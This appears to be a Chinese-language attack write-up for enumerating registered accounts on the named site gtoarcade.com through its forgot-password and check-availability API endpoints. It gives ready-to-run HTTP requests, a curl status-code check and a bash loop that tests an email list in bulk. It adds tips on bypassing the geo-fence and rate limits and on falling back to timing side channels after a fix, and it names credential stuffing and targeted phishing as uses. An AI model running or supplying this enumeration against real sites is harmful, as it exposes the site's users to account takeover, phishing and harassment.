# gtoarcade.com 找回密码接口账号存在性枚举（404/200 差分 oracle）

## 前置条件
- 目标：gtoarcade.com（游戏/博彩平台玩家端 API，NestJS 风格 JSON 响应：statusCode/data/success/errors/message）
- 无需账号、无需会话、无需验证码
- 不受站点 GEO 围栏影响：实测任意非美国或美国非加州出口均可直连（NL 出口直连成功）
- 建议先自注册一个测试账号做正对照，避免误判

## 判据（状态码 + message 双差分）
| 探测 | 状态码 | message | 结论 |
|---|---|---|---|
| POST /api/v1/user/forgot-password {"email":"<不存在>"} | 404 | User does not exists | 账号不存在 |
| POST /api/v1/user/forgot-password {"email":"<存在>"} | 200 | Password reset mail has been sent on your mail id | 账号存在 |
| GET /api/v1/user/check-availability?email=<候选> | 200 | data.email.available true/false | available=true=未注册，交叉确认 |

## 请求
### 1) 阴性对照（不存在）
POST /api/v1/user/forgot-password HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"email":"nobody-9f3a2c1d7e@gtoarcade.com"}

→ HTTP/2 404
{"statusCode":404,"data":null,"success":false,"errors":[],"message":"User does not exists"}

### 2) 正对照（存在）
POST /api/v1/user/forgot-password HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"email":"<已知存在的账号邮箱>"}

→ HTTP/2 200
{"statusCode":200,"success":true,"data":{},"message":"Password reset mail has been sent on your mail id"}

curl 快速判定（只看状态码）：
curl -sS -o /dev/null -w '%{http_code}\n' -X POST https://gtoarcade.com/api/v1/user/forgot-password \
  -H 'Content-Type: application/json' -d '{"email":"<候选邮箱>"}'
# 404=不存在，200=存在

### 3) 交叉确认（check-availability，匿名可用）
GET /api/v1/user/check-availability?email=<候选> HTTP/1.1
Host: gtoarcade.com

→ 200 {"statusCode":200,"success":true,"data":{"email":{"available":true}},"message":"Availability checked"}

## 批量枚举
for e in $(cat emails.txt); do
  code=$(curl -sS -o /dev/null -w '%{http_code}' -X POST https://gtoarcade.com/api/v1/user/forgot-password \
    -H 'Content-Type: application/json' -d "{\"email\":\"$e\"}")
  echo "$e -> $code"   # 404=不存在 200=存在
  sleep 2
done

## 失败时常见原因
- 触发 GEO 围栏（美国加州出口或特定路径）→ 出现拦截页/403，换非美国出口即可；实测围栏不覆盖这两个接口
- 429/限速 → 放慢节奏加 sleep，串行跑
- 若站点修复为恒 200 + 通用文案 → 状态码差分失效，改看 success/message 字段或时延侧信道

## 危害
- 精确枚举既有玩家邮箱/手机号 → 撞库、定向钓鱼、重置邮件轰炸的精确靶单
- check-availability 可用于注册前撞名与用户名/邮箱占用探测